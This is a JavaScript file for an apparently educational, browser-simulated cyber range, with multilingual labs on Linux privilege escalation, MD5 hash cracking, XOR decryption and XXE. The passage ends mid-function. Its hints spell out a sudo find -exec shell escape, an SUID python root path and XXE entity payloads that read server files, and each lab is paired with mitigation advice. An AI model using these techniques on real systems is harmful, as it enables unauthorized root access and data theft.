/* VYROXX Cyber Range: labs (part 3). Everything here is a SIMULATION that runs in the browser. Nothing touches a real system.
   New labs: privesc, hashcrack, xorcrypto, xxe, detect, triage. Needs cyberrange-labs.js first (window.VXR_LABS, window.VXR_H). */
(function(){
"use strict";
var L=window.VXR_LABS=window.VXR_LABS||[],H=window.VXR_H;
if(!H)return;
var esc=H.esc;
function tag(seed,k,n){return H.h53(seed+k).toString(36).slice(0,n||8)}
function norm(s){return String(s).trim().toLowerCase()}
function argv(s){var a=[],cur="",q="",i,c,has=false;for(i=0;i<s.length;i++){c=s[i];if(q){if(c===q)q="";else cur+=c;continue}if(c==="'"||c==='"'){q=c;has=true;continue}if(/\s/.test(c)){if(cur||has){a.push(cur);cur="";has=false}continue}cur+=c}if(cur||has)a.push(cur);return a}
/* MD5 (RFC 1321) */
function md5(str){
  var utf=unescape(encodeURIComponent(str)),n=utf.length,i,K=[],S=[7,12,17,22,7,12,17,22,7,12,17,22,7,12,17,22,5,9,14,20,5,9,14,20,5,9,14,20,5,9,14,20,4,11,16,23,4,11,16,23,4,11,16,23,4,11,16,23,6,10,15,21,6,10,15,21,6,10,15,21,6,10,15,21];
  for(i=0;i<64;i++)K[i]=Math.floor(Math.abs(Math.sin(i+1))*4294967296)|0;
  var len=(((n+8)>>6)+1)*16,w=new Array(len);for(i=0;i<len;i++)w[i]=0;
  for(i=0;i<n;i++)w[i>>2]|=utf.charCodeAt(i)<<((i%4)*8);
  w[n>>2]|=0x80<<((n%4)*8);w[len-2]=n*8;
  var a0=0x67452301|0,b0=0xefcdab89|0,c0=0x98badcfe|0,d0=0x10325476|0;
  for(var o=0;o<len;o+=16){var A=a0,B=b0,C=c0,D=d0,F,g;
    for(i=0;i<64;i++){
      if(i<16){F=(B&C)|(~B&D);g=i}else if(i<32){F=(D&B)|(~D&C);g=(5*i+1)%16}else if(i<48){F=B^C^D;g=(3*i+5)%16}else{F=C^(B|~D);g=(7*i)%16}
      F=(F+A+K[i]+w[o+g])|0;A=D;D=C;C=B;B=(B+((F<<S[i])|(F>>>(32-S[i]))))|0}
    a0=(a0+A)|0;b0=(b0+B)|0;c0=(c0+C)|0;d0=(d0+D)|0}
  function hx(x){var s="";for(var j=0;j<4;j++)s+=("0"+((x>>>(j*8))&255).toString(16)).slice(-2);return s}
  return hx(a0)+hx(b0)+hx(c0)+hx(d0);
}
H.md5=md5;
(function(){
  if(document.getElementById("vxr-l3css"))return;
  var s=document.createElement("style");s.id="vxr-l3css";
  s.textContent=".tbl{width:100%;border-collapse:collapse;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12.5px}.tbl th,.tbl td{text-align:start;padding:4px 8px;border-bottom:1px solid var(--line);white-space:nowrap}.tbl th{color:var(--muted);font-weight:700;position:sticky;top:0;background:var(--surface)}"
  +".tblw{max-height:300px;overflow:auto;border:1px solid var(--line);border-radius:10px;margin-top:8px}.qs{font-size:13px;min-height:1.2em;margin-top:2px}.qs.ok{color:var(--ok)}.qs.bad{color:var(--hot)}"
  +".app.one{grid-template-columns:1fr}.mini{font-size:13px;color:var(--muted);margin:6px 0 0}.alr{border:1px solid var(--line);border-radius:12px;padding:10px 12px;margin:8px 0}.alr h4{margin:0 0 4px;font-size:15px}.alr pre{margin:6px 0}.sev{font-size:12px;font-weight:800;padding:1px 9px;border-radius:99px;border:1px solid var(--warn);color:var(--warn);margin-inline-start:8px}";
  document.head.appendChild(s);
})();
function msgBox(node,ok,html){node.innerHTML=html?'<div class="msg '+(ok?"ok":"bad")+'">'+html+"</div>":""}

/* ============ LAB 17: Linux privilege escalation ============ */
L.push({id:"privesc",cat:"linux",diff:3,pts:150,icon:"🔓",
t:{
en:{n:"Linux Privilege Escalation",b:"You have a low-privilege shell on a Linux server. Find a misconfiguration, become root and read /root/flag.txt.",h:["Start with the basics: id, ls, and what you are allowed to run with sudo (sudo -l).","Some programs can run other programs. If sudo lets you run find as root, find’s -exec option can start a shell.","Try: sudo find . -exec /bin/sh \\;  then check who you are with id and read /root/flag.txt. (An SUID python also works: find / -perm -4000.)"],l:"Privilege escalation usually abuses misconfiguration: permissive sudo rules, SUID binaries and weak file permissions. Apply least privilege, never allow sudo on programs that can spawn shells (see GTFOBins), audit SUID files and keep systems patched."},
ar:{n:"رفع الصلاحيات في لينكس",b:"معك طرفية محدودة الصلاحيات على خادم لينكس. اعثر على خطأ في الإعداد، وصِر root، واقرأ /root/flag.txt.",h:["ابدأ بالأساسيات: id وls وما يُسمح لك بتشغيله عبر sudo (sudo -l).","بعض البرامج تشغّل برامج أخرى. إن سمح لك sudo بتشغيل find كمستخدم root فخيار -exec في find يستطيع تشغيل صدفة.","جرّب: sudo find . -exec /bin/sh \\;  ثم تحقق من هويتك بـ id واقرأ /root/flag.txt. (وpython ذو SUID يعمل أيضًا: find / -perm -4000.)"],l:"رفع الصلاحيات يستغل غالبًا أخطاء الإعداد: قواعد sudo متساهلة، وملفات SUID، وصلاحيات ملفات ضعيفة. طبّق أقل الصلاحيات، ولا تسمح بـ sudo لبرامج تستطيع تشغيل صدفة (انظر GTFOBins)، وراجع ملفات SUID، وحدّث الأنظمة."},
fr:{n:"Élévation de privilèges Linux",b:"Vous avez un shell à faibles privilèges sur un serveur Linux. Trouvez une mauvaise configuration, devenez root et lisez /root/flag.txt.",h:["Commencez par les bases : id, ls et ce que sudo vous autorise (sudo -l).","Certains programmes peuvent lancer d’autres programmes. Si sudo vous laisse lancer find en root, l’option -exec de find peut ouvrir un shell.","Essayez : sudo find . -exec /bin/sh \\;  puis vérifiez avec id et lisez /root/flag.txt. (Un python SUID marche aussi : find / -perm -4000.)"],l:"L’élévation de privilèges exploite surtout des erreurs de configuration : règles sudo trop larges, binaires SUID, permissions faibles. Appliquez le moindre privilège, n’autorisez jamais sudo sur des programmes pouvant lancer un shell (voir GTFOBins), auditez les fichiers SUID et mettez à jour."},
es:{n:"Escalada de privilegios en Linux",b:"Tienes un shell con pocos privilegios en un servidor Linux. Encuentra una mala configuración, hazte root y lee /root/flag.txt.",h:["Empieza por lo básico: id, ls y lo que sudo te permite ejecutar (sudo -l).","Algunos programas pueden lanzar otros programas. Si sudo te deja ejecutar find como root, la opción -exec de find puede abrir un shell.","Prueba: sudo find . -exec /bin/sh \\;  y comprueba con id; luego lee /root/flag.txt. (Un python con SUID también sirve: find / -perm -4000.)"],l:"La escalada de privilegios suele abusar de errores de configuración: reglas sudo permisivas, binarios SUID y permisos débiles. Aplica mínimo privilegio, no permitas sudo en programas que abran un shell (ver GTFOBins), audita los SUID y mantén el sistema actualizado."}},
mount:function(box,ctx){
  var HOST="srv-intra-02",root=false,cwd="/home/student",hist=[],hi=0;
  var fs={"/home/student/notes.txt":"Admin notes\n- nightly backups run through sudo find (see sudoers)\n- python3.8 keeps SUID for the old monitoring script. TODO: remove","/home/student/.bash_history":"ls\ncat notes.txt\nsudo -l","/etc/hostname":HOST,"/etc/passwd":"root:x:0:0:root:/root:/bin/bash\nstudent:x:1000:1000::/home/student:/bin/bash","/etc/sudoers":"root ALL=(ALL:ALL) ALL\nstudent ALL=(root) NOPASSWD: /usr/bin/find","/root/flag.txt":ctx.flag,"/var/backups/readme.txt":"Backups are stored here every night."};
  var dirs=["/","/home","/home/student","/etc","/root","/var","/var/backups"];
  function rootOnly(p){return p.indexOf("/root")===0||p==="/etc/sudoers"}
  function res(p){if(!p)return cwd;if(p==="~")return"/home/student";if(p[0]!=="/")p=cwd+"/"+p;var o=[];p.split("/").forEach(function(s){if(!s||s===".")return;if(s==="..")o.pop();else o.push(s)});return"/"+o.join("/")}
  function ls(p,all,asRoot){p=res(p);if(rootOnly(p)&&!asRoot&&dirs.indexOf(p)>-1)return"ls: cannot open directory '"+p+"': Permission denied";
    if(dirs.indexOf(p)<0)return fs[p]!==undefined?p.split("/").pop():"ls: cannot access '"+p+"': No such file or directory";
    var n={};Object.keys(fs).concat(dirs).forEach(function(k){if(k!==p&&k.indexOf(p==="/"?"/":p+"/")===0){var r=k.slice(p==="/"?1:p.length+1);if(r&&r.indexOf("/")<0)n[r]=dirs.indexOf(k)>-1}});
    var a=Object.keys(n).sort();if(!all)a=a.filter(function(x){return x[0]!=="."});return a.map(function(x){return x+(n[x]?"/":"")}).join("  ")}
  function cat(a,asRoot){return a.map(function(f){var p=res(f);if(fs[p]===undefined)return"cat: "+f+": No such file or directory";if(rootOnly(p)&&!asRoot)return"cat: "+f+": Permission denied";return fs[p]}).join("\n")}
  box.innerHTML='<div class="term" id="tm"><div class="term-out" id="to"></div><div class="term-in"><span id="tp"></span><input id="ti" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="terminal input"></div></div>';
  var out=box.querySelector("#to"),inp=box.querySelector("#ti"),pr=box.querySelector("#tp"),tm=box.querySelector("#tm");
  function prompt(){pr.textContent=(root?"root":"student")+"@"+HOST+":"+(cwd==="/home/student"?"~":cwd)+(root?"# ":"$ ")}
  function say(t,cls){if(t===""&&!cls)return;var d=document.createElement("div");if(cls)d.className=cls;d.innerHTML=esc(t).replace(esc(ctx.flag),'<span class="flag">'+esc(ctx.flag)+"</span>");out.appendChild(d);out.scrollTop=out.scrollHeight}
  function becomeRoot(){root=true;prompt();return""}
  function run(a,asRoot){
    var c=a[0],r;
    switch(c){
      case"id":return asRoot?"uid=0(root) gid=0(root) groups=0(root)":"uid=1000(student) gid=1000(student) groups=1000(student)";
      case"whoami":return asRoot?"root":"student";
      case"pwd":return cwd;
      case"hostname":return HOST;
      case"uname":return"Linux "+HOST+" 5.15.0-91-generic x86_64 GNU/Linux";
      case"ls":{var all=a.some(function(x){return/^-.*a/.test(x)}),d=a.slice(1).filter(function(x){return x[0]!=="-"})[0];return ls(d,all,asRoot)}
      case"cat":return cat(a.slice(1),asRoot);
      case"cd":{var p=res(a[1]||"~");if(dirs.indexOf(p)<0)return"bash: cd: "+(a[1]||"")+": No such file or directory";if(rootOnly(p)&&!asRoot)return"bash: cd: "+a[1]+": Permission denied";cwd=p;prompt();return""}
      case"find":return find(a.slice(1),asRoot);
      case"sudo":return sudo(a.slice(1));
      case"python3.8":case"/usr/bin/python3.8":case"python3":case"python":return py(a,c);
      case"sh":case"bash":case"/bin/sh":case"/bin/bash":return"";
      case"exit":case"logout":if(root){root=false;prompt();return""}return"logout";
      case"clear":out.innerHTML="";return"";
      case"help":return"Available: help id whoami pwd hostname uname ls [-la] cd cat find sudo python3.8 exit clear\nTip: start with  sudo -l  and  find / -perm -4000 2>/dev/null";
      default:return c+": command not found"}
  }
  function find(a,asRoot){
    a=a.filter(function(x){return x!=="2>/dev/null"});
    var ex=a.indexOf("-exec");
    if(ex>-1){
      var sub=[],i=ex+1;for(;i<a.length&&a[i]!==";"&&a[i]!=="\\;";i++)sub.push(a[i]);
      var start=a[0]&&a[0][0]!=="-"?a[0]:".";sub=sub.map(function(x){return x==="{}"?start:x});
      if(!sub.length)return"find: missing argument to `-exec'";
      if(/^(\/bin\/)?(sh|bash)$/.test(sub[0])||sub[0]==="/usr/bin/bash"){if(asRoot){becomeRoot();return""}return""}
      return run(sub,asRoot);
    }
    if(a.indexOf("-perm")>-1){var pm=a[a.indexOf("-perm")+1]||"";if(/4000|u=s|\/4000/.test(pm))return"/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/mount\n/usr/bin/python3.8\n/usr/bin/chsh";return""}
    var nm=a.indexOf("-name")>-1?a[a.indexOf("-name")+1]:null,base=res(a[0]&&a[0][0]!=="-"?a[0]:".");
    var hits=Object.keys(fs).filter(function(k){return k.indexOf(base==="/"?"/":base+"/")===0&&(!nm||new RegExp("^"+nm.replace(/[.+^${}()|[\]\\]/g,"\\$&").replace(/\*/g,".*")+"$").test(k.split("/").pop()))&&(asRoot||!rootOnly(k))});
    return hits.join("\n");
  }
  function sudo(a){
    if(a[0]==="-l")return"Matching Defaults entries for student on "+HOST+":\n    env_reset, mail_badpass\n\nUser student may run the following commands on "+HOST+":\n    (root) NOPASSWD: /usr/bin/find";
    if(!a.length)return"usage: sudo [-l] command";
    if(a[0]==="find"||a[0]==="/usr/bin/find")return find(a.slice(1),true);
    return"Sorry, user student is not allowed to execute '"+a.join(" ")+"' as root on "+HOST+".";
  }
  function py(a,c){
    var ci=a.indexOf("-c"),code=ci>-1?a[ci+1]||"":"";
    if(ci<0)return"Python 3.8 interactive mode is disabled in this simulation. Use  -c '<code>'";
    var suid=(c==="python3.8"||c==="/usr/bin/python3.8");
    if(/os\.setuid\(\s*0\s*\)/.test(code)){
      if(!suid)return"Traceback (most recent call last):\n  PermissionError: [Errno 1] Operation not permitted";
      if(/os\.(system|execl|execv|execvp)\s*\(\s*['"]?(\/bin\/)?(sh|bash)|pty\.spawn/.test(code)){becomeRoot();return""}
      return"";
    }
    if(/print\s*\(/.test(code)){var m=/print\s*\(\s*['"]([^'"]*)['"]\s*\)/.exec(code);return m?m[1]:""}
    return"";
  }
  function exec(line){
    var t=line.trim();if(!t)return;say(pr.textContent+t,"cmd");hist.push(t);hi=hist.length;
    var a=argv(t);if(!a.length)return;
    say(run(a,root));
  }
  inp.addEventListener("keydown",function(e){
    if(e.key==="Enter"){exec(inp.value);inp.value=""}
    else if(e.key==="ArrowUp"){if(hi>0){hi--;inp.value=hist[hi]}e.preventDefault()}
    else if(e.key==="ArrowDown"){if(hi<hist.length-1){hi++;inp.value=hist[hi]}else{hi=hist.length;inp.value=""}e.preventDefault()}
  });
  tm.addEventListener("click",function(){inp.focus()});
  prompt();say("Welcome to "+HOST+". You are logged in as a regular user. Type help.");say("");
}});

/* ============ LAB 18: password hash cracking ============ */
L.push({id:"hashcrack",cat:"crypto",diff:2,pts:100,icon:"🧂",
t:{
en:{n:"Cracking Password Hashes",b:"A database dump leaked. Passwords are stored as MD5 hashes; one account is salted. Crack the weak passwords with the wordlist, then log in to the deploy console.",h:["MD5 is fast and has no built-in salt. Hashing every word of a wordlist and comparing is called a dictionary attack.","Run the attack in the default format first. Some rows show a salt: those are hashed as salt + password.","Choose the format md5(salt+pass) and run again. Log in as svc_deploy with the password you cracked."],l:"Never store passwords with fast hashes such as MD5 or SHA-1. Use a slow, salted password hash (bcrypt, scrypt, Argon2), enforce long unique passwords, and add rate limiting and MFA. Salts stop precomputed tables, and slow hashes make guessing expensive."},
ar:{n:"كسر هاشات كلمات المرور",b:"تسرّب تفريغ لقاعدة بيانات. كلمات المرور مخزّنة بهاش MD5 وأحد الحسابات مملّح (salt). اكسر كلمات المرور الضعيفة بقائمة الكلمات ثم ادخل إلى لوحة النشر.",h:["MD5 سريع وبلا ملح مدمج. تهشير كل كلمة في قائمة ومقارنتها يسمى هجوم القاموس.","شغّل الهجوم أولًا بالصيغة الافتراضية. بعض الصفوف لها ملح: يُهشَّر فيها salt + password.","اختر الصيغة md5(salt+pass) وأعد التشغيل. ادخل بحساب svc_deploy بكلمة المرور التي كسرتها."],l:"لا تخزّن كلمات المرور بهاش سريع مثل MD5 أو SHA-1. استعمل هاشًا بطيئًا ومملّحًا (bcrypt أو scrypt أو Argon2)، وفرض كلمات مرور طويلة وفريدة، وأضف تحديد المحاولات والمصادقة متعددة العوامل. الملح يمنع الجداول المحسوبة مسبقًا، والهاش البطيء يجعل التخمين مكلفًا."},
fr:{n:"Casser des hachages de mots de passe",b:"Un dump de base de données a fuité. Les mots de passe sont en MD5 ; un compte est salé. Cassez les mots de passe faibles avec la liste de mots puis connectez-vous à la console de déploiement.",h:["MD5 est rapide et sans sel intégré. Hacher chaque mot d’une liste et comparer s’appelle une attaque par dictionnaire.","Lancez d’abord l’attaque au format par défaut. Certaines lignes ont un sel : elles sont hachées en sel + mot de passe.","Choisissez le format md5(sel+mdp) et relancez. Connectez-vous avec svc_deploy et le mot de passe trouvé."],l:"Ne stockez jamais de mots de passe avec des hachages rapides comme MD5 ou SHA-1. Utilisez un hachage lent et salé (bcrypt, scrypt, Argon2), imposez des mots de passe longs et uniques et ajoutez limitation de débit et MFA. Le sel bloque les tables précalculées, la lenteur rend les essais coûteux."},
es:{n:"Descifrar hashes de contraseñas",b:"Se filtró un volcado de base de datos. Las contraseñas están en MD5 y una cuenta lleva sal. Descifra las contraseñas débiles con la lista de palabras y entra a la consola de despliegue.",h:["MD5 es rápido y no tiene sal incorporada. Hashear cada palabra de una lista y comparar se llama ataque de diccionario.","Ejecuta primero el ataque con el formato por defecto. Algunas filas tienen sal: se hashean como sal + contraseña.","Elige el formato md5(sal+pass) y repite. Entra como svc_deploy con la contraseña obtenida."],l:"Nunca guardes contraseñas con hashes rápidos como MD5 o SHA-1. Usa un hash lento y con sal (bcrypt, scrypt, Argon2), exige contraseñas largas y únicas y añade límite de intentos y MFA. La sal evita tablas precalculadas y la lentitud encarece cada intento."}},
mount:function(box,ctx){
  var WL=["123456","password","qwerty","letmein","dragon","monkey","sunshine","princess","football","welcome","shadow","master","hello123","admin123","iloveyou","trustno1","batman","superman","michael","freedom","whatever","starwars","pokemon","cheese","summer","winter","spring","autumn","london","paris","madrid","rabat","casablanca","marrakech","fes2024","atlas","sahara","couscous","tajine","barcelona","realmadrid","wydad","raja","lion","tiger","panther","falcon","cobra","phoenix","thunder","matrix","hunter2","passw0rd","qwerty123","azerty","motdepasse","contrasena","rockyou","changeme"];
  var R=H.rng(ctx.seed+"hc"),pick=function(){return Math.floor(R()*WL.length)};
  var a=pick(),b=pick(),c=pick();while(b===a)b=pick();while(c===a||c===b)c=pick();
  var salt=tag(ctx.seed,"salt",6),salt2=tag(ctx.seed,"salt2",6);
  var rows=[{u:"admin",h:md5(WL[a])},{u:"jdoe",h:md5(WL[b])},{u:"mlee",h:md5(tag(ctx.seed,"strong1",14)+"#K")},{u:"svc_deploy",s:salt,h:md5(salt+WL[c])},{u:"carol",s:salt2,h:md5(salt2+tag(ctx.seed,"strong2",14)+"!Q")}];
  var dump=rows.map(function(r){return r.u+":"+(r.s?r.s+":":"")+r.h}).join("\n");
  box.innerHTML='<div class="app"><div class="app-card"><h3>🗃️ Leaked users table</h3><p class="app-sub">user:hash  ·  user:salt:hash</p><pre class="code plain" id="hcD">'+esc(dump)+'</pre>'+
  '<h3 style="margin-top:14px">⚙️ Dictionary attack</h3><div class="row wrap"><label class="grow">Hash format<select id="hcF"><option value="plain">md5(pass)</option><option value="sp">md5(salt+pass)</option><option value="ps">md5(pass+salt)</option></select></label><button class="abtn" id="hcR">Run wordlist ('+WL.length+' words)</button></div><pre class="code plain resp" id="hcO">—</pre>'+
  '<label>Hash calculator (md5)<input id="hcC" autocomplete="off" spellcheck="false" placeholder="type any text"></label><pre class="code plain" id="hcH">—</pre></div>'+
  '<div class="app-card"><h3>🔐 Deploy console</h3><p class="app-sub">Sign in with a cracked account.</p><label>Username<input id="hcU" autocomplete="off" spellcheck="false"></label><label>Password<input id="hcP" autocomplete="off" spellcheck="false"></label><div class="row"><button class="abtn" id="hcL">Sign in</button></div><div id="hcM"></div>'+
  '<details style="margin-top:12px"><summary>Wordlist</summary><pre class="code plain" style="max-height:200px;overflow:auto">'+esc(WL.join("\n"))+"</pre></details></div></div>";
  var O=box.querySelector("#hcO");
  box.querySelector("#hcR").onclick=function(){
    var f=box.querySelector("#hcF").value,res=[],found=0;
    rows.forEach(function(r){var hit=null;WL.some(function(w){var h=f==="plain"?md5(w):(r.s?(f==="sp"?md5(r.s+w):md5(w+r.s)):md5(w));if(h===r.h){hit=w;return true}return false});
      if(hit){found++;res.push("[cracked] "+r.u+" : "+hit)}else res.push("[  --  ] "+r.u+" : not found")});
    O.textContent="format: "+f+"\n"+res.join("\n")+"\n\n"+found+" / "+rows.length+" cracked";
  };
  box.querySelector("#hcC").addEventListener("input",function(e){box.querySelector("#hcH").textContent=e.target.value?md5(e.target.value):"—"});
  box.querySelector("#hcL").onclick=function(){
    var u=box.querySelector("#hcU").value.trim(),p=box.querySelector("#hcP").value,m=box.querySelector("#hcM");
    if(u==="svc_deploy"&&p===WL[c])msgBox(m,true,"Welcome, svc_deploy. Deploy token:<br><span class=\"flag\">"+esc(ctx.flag)+"</span>");
    else if(u==="admin"&&p===WL[a])msgBox(m,true,"Logged in as admin, but this console has nothing for you. Another account looks more interesting…");
    else msgBox(m,false,"Invalid credentials.");
  };
}});

/* ============ LAB 19: XOR cipher ============ */
L.push({id:"xorcrypto",cat:"crypto",diff:1,pts:50,icon:"⊕",
t:{
en:{n:"XOR Cipher",b:"A message was encrypted by XOR-ing every byte with one secret byte. The ciphertext is shown in hex. Recover the key and read the flag.",h:["XOR is its own inverse: ciphertext XOR key = plaintext. Every byte uses the same key.","You can guess the start of the message: it begins with “the vault code is”. The first letter t XOR the first cipher byte gives the key.","Use the key finder with the first cipher byte and the letter t, then type the key (decimal or 0x hex) in the decoder."],l:"XOR with a short repeating key is trivially broken with known plaintext or frequency analysis. It is a building block (stream ciphers, one-time pads) but only safe when the key is random, as long as the message and never reused."},
ar:{n:"تشفير XOR",b:"شُفّرت رسالة بعملية XOR لكل بايت مع بايت سري واحد. النص المشفّر معروض بالست عشري. استرجع المفتاح واقرأ العلم.",h:["XOR عكس نفسه: النص المشفّر XOR المفتاح = النص الأصلي. كل البايتات تستعمل المفتاح نفسه.","يمكنك تخمين بداية الرسالة: تبدأ بـ «the vault code is». الحرف الأول t XOR أول بايت مشفّر يعطيك المفتاح.","استعمل أداة إيجاد المفتاح مع أول بايت مشفّر والحرف t، ثم اكتب المفتاح (عشريًا أو 0x) في أداة الفك."],l:"XOR بمفتاح قصير متكرر يُكسر بسهولة بالنص المعروف أو تحليل التكرار. هو لبنة أساسية (التشفير التدفقي، الوسادة لمرة واحدة) لكنه آمن فقط حين يكون المفتاح عشوائيًا وبطول الرسالة ولا يُعاد استعماله."},
fr:{n:"Chiffre XOR",b:"Un message a été chiffré en faisant un XOR de chaque octet avec un octet secret unique. Le chiffré est affiché en hexadécimal. Retrouvez la clé et lisez le flag.",h:["Le XOR est son propre inverse : chiffré XOR clé = clair. Chaque octet utilise la même clé.","Vous pouvez deviner le début : « the vault code is ». La première lettre t XOR le premier octet chiffré donne la clé.","Utilisez l’outil avec le premier octet chiffré et la lettre t, puis saisissez la clé (décimal ou 0x) dans le décodeur."],l:"Un XOR avec une clé courte répétée se casse trivialement avec un clair connu ou l’analyse de fréquences. C’est une brique de base (chiffrements de flux, masque jetable) mais sûre seulement avec une clé aléatoire, aussi longue que le message et jamais réutilisée."},
es:{n:"Cifrado XOR",b:"Un mensaje se cifró haciendo XOR de cada byte con un único byte secreto. El cifrado se muestra en hexadecimal. Recupera la clave y lee la flag.",h:["XOR es su propia inversa: cifrado XOR clave = claro. Todos los bytes usan la misma clave.","Puedes adivinar el inicio: «the vault code is». La primera letra t XOR el primer byte cifrado da la clave.","Usa la herramienta con el primer byte cifrado y la letra t y escribe la clave (decimal o 0x) en el decodificador."],l:"Un XOR con clave corta repetida se rompe con texto conocido o análisis de frecuencias. Es una pieza básica (cifrados de flujo, one-time pad), pero solo es seguro con clave aleatoria, tan larga como el mensaje y nunca reutilizada."}},
mount:function(box,ctx){
  var key=17+H.h53(ctx.seed+"xork")%230,plain="the vault code is "+ctx.flag+" - destroy after reading",hex="";
  for(var i=0;i<plain.length;i++)hex+=("0"+(plain.charCodeAt(i)^key).toString(16)).slice(-2);
  function byteOf(s){s=String(s).trim().toLowerCase();var v=/^0x[0-9a-f]+$/.test(s)?parseInt(s,16):(/^[0-9a-f]{2}$/.test(s)&&/[a-f]/.test(s)?parseInt(s,16):parseInt(s,10));return isNaN(v)||v<0||v>255?null:v}
  box.innerHTML='<div class="app"><div class="app-card"><h3>📨 Intercepted message (hex)</h3><pre class="code plain" id="xrC">'+hex.replace(/(.{48})/g,"$1\n")+'</pre><p class="mini">Every byte was XOR-ed with the same secret byte (1–255).</p>'+
  '<label>Key <small>(decimal or 0x hex)</small><input id="xrK" autocomplete="off" spellcheck="false" placeholder="e.g. 42 or 0x2a"></label><pre class="code plain resp" id="xrO">…</pre></div>'+
  '<div class="app-card"><h3>🧮 Key finder</h3><p class="app-sub">key = cipher byte XOR plain byte</p><label>Cipher byte (2 hex digits)<input id="xrA" maxlength="4" autocomplete="off" spellcheck="false" placeholder="first byte of the ciphertext"></label><label>Plain letter<input id="xrB" maxlength="1" autocomplete="off" spellcheck="false" placeholder="t"></label><pre class="code plain" id="xrR">key: —</pre></div></div>';
  var K=box.querySelector("#xrK"),O=box.querySelector("#xrO"),A=box.querySelector("#xrA"),B=box.querySelector("#xrB"),Rr=box.querySelector("#xrR");
  K.addEventListener("input",function(){var k=byteOf(K.value);if(k===null){O.textContent="…";return}var o="";for(var i=0;i<hex.length;i+=2){var c=parseInt(hex.substr(i,2),16)^k;o+=c>=32&&c<127?String.fromCharCode(c):"·"}O.textContent=o});
  function f(){var t=A.value.trim().toLowerCase().replace(/^0x/,""),a=/^[0-9a-f]{1,2}$/.test(t)?parseInt(t,16):null,b=B.value?B.value.charCodeAt(0):null;if(a===null||b===null){Rr.textContent="key: —";return}var k=a^b;Rr.textContent="key: "+k+"  (0x"+k.toString(16)+")"}
  A.addEventListener("input",f);B.addEventListener("input",f);
}});

/* ============ LAB 20: XXE ============ */
L.push({id:"xxe",cat:"web",diff:3,pts:150,icon:"📄",
t:{
en:{n:"XML External Entity (XXE)",b:"An order form accepts XML. Its parser resolves external entities. Make it read a secret file from the server and show you the flag.",h:["XML can declare entities in a DOCTYPE. An entity can point at a file: <!ENTITY x SYSTEM \"file:///etc/hostname\">.","The app prints the content of the <note> element. If you use &x; in the note, the parser replaces it with the file’s content.","The secret file is /var/www/secret/flag.txt. Declare an entity for it and use it inside <note>. Then try switching on “Patched parser”."],l:"XML parsers must not resolve external entities or DTDs from untrusted input. Disable DOCTYPE/external entities (or use a safe parser configuration), prefer simpler formats such as JSON, and keep secrets out of the files the web server can read."},
ar:{n:"كيانات XML الخارجية (XXE)",b:"نموذج طلب يقبل XML. ومحلله يحلّ الكيانات الخارجية. اجعله يقرأ ملفًا سريًا من الخادم ويعرض لك العلم.",h:["يمكن في XML التصريح بكيانات داخل DOCTYPE. ويمكن لكيان أن يشير إلى ملف: <!ENTITY x SYSTEM \"file:///etc/hostname\">.","التطبيق يعرض محتوى العنصر <note>. إن استعملت &x; داخل الملاحظة استبدلها المحلل بمحتوى الملف.","الملف السري هو /var/www/secret/flag.txt. صرّح بكيان له واستعمله داخل <note>. ثم جرّب تشغيل «محلل مُصحَّح»."],l:"يجب ألا تحلّ محللات XML الكيانات الخارجية أو DTD من مدخلات غير موثوقة. عطّل DOCTYPE والكيانات الخارجية (أو استعمل إعدادًا آمنًا)، وفضّل صيغًا أبسط مثل JSON، وأبعد الأسرار عن الملفات التي يقرؤها خادم الويب."},
fr:{n:"Entités externes XML (XXE)",b:"Un formulaire de commande accepte du XML. Son analyseur résout les entités externes. Faites-lui lire un fichier secret du serveur et afficher le flag.",h:["XML peut déclarer des entités dans un DOCTYPE. Une entité peut pointer vers un fichier : <!ENTITY x SYSTEM \"file:///etc/hostname\">.","L’application affiche le contenu de l’élément <note>. Si vous utilisez &x; dans la note, l’analyseur le remplace par le contenu du fichier.","Le fichier secret est /var/www/secret/flag.txt. Déclarez une entité pour lui et utilisez-la dans <note>. Essayez ensuite « Analyseur corrigé »."],l:"Les analyseurs XML ne doivent pas résoudre d’entités externes ni de DTD issues d’une saisie non fiable. Désactivez DOCTYPE/entités externes (ou une configuration sûre), préférez des formats simples comme JSON et gardez les secrets hors des fichiers lisibles par le serveur web."},
es:{n:"Entidades externas XML (XXE)",b:"Un formulario de pedido acepta XML. Su analizador resuelve entidades externas. Haz que lea un archivo secreto del servidor y te muestre la flag.",h:["XML puede declarar entidades en un DOCTYPE. Una entidad puede apuntar a un archivo: <!ENTITY x SYSTEM \"file:///etc/hostname\">.","La aplicación muestra el contenido del elemento <note>. Si usas &x; en la nota, el analizador lo sustituye por el contenido del archivo.","El archivo secreto es /var/www/secret/flag.txt. Declara una entidad para él y úsala en <note>. Luego prueba «Analizador corregido»."],l:"Los analizadores XML no deben resolver entidades externas ni DTD de entradas no confiables. Desactiva DOCTYPE/entidades externas (o usa una configuración segura), prefiere formatos simples como JSON y mantén los secretos fuera de los archivos legibles por el servidor web."}},
mount:function(box,ctx){
  var FILES={"/etc/hostname":"shop-web-01","/etc/passwd":"root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin","/var/www/secret/flag.txt":ctx.flag,"/var/www/html/index.html":"<h1>Acme Shop</h1>"};
  var sample='<?xml version="1.0"?>\n<order>\n  <product>USB-C cable</product>\n  <qty>2</qty>\n  <note>Please deliver after 6 pm</note>\n</order>';
  box.innerHTML='<div class="app"><div class="app-card"><h3>🛒 Acme Shop · Bulk order (XML)</h3><textarea class="code area" id="xxX" rows="10" spellcheck="false">'+esc(sample)+'</textarea><div class="row"><button class="abtn" id="xxS">Submit order</button><label class="sw"><input type="checkbox" id="xxP"><span></span> Patched parser</label></div></div>'+
  '<div class="app-card"><h3>🧾 Server response</h3><pre class="code plain resp" id="xxO">Ready.</pre><div class="app-dbg"><b>🛠 Parser log</b><pre class="code" id="xxL">—</pre></div></div></div>';
  var X=box.querySelector("#xxX"),O=box.querySelector("#xxO"),Lg=box.querySelector("#xxL");
  box.querySelector("#xxS").onclick=function(){
    var xml=X.value,log=[],patched=box.querySelector("#xxP").checked,ents={};
    var dt=/<!DOCTYPE[^\[>]*\[([\s\S]*?)\]\s*>/i.exec(xml);
    if(/<!DOCTYPE/i.test(xml)){
      if(patched){O.textContent="400 Bad Request\nDOCTYPE is disallowed";Lg.textContent="parser: DTDs and external entities are disabled → request rejected";return}
      var body=dt?dt[1]:"";body.replace(/<!ENTITY\s+(\w+)\s+SYSTEM\s+["']([^"']+)["']\s*>/gi,function(m,n,u){
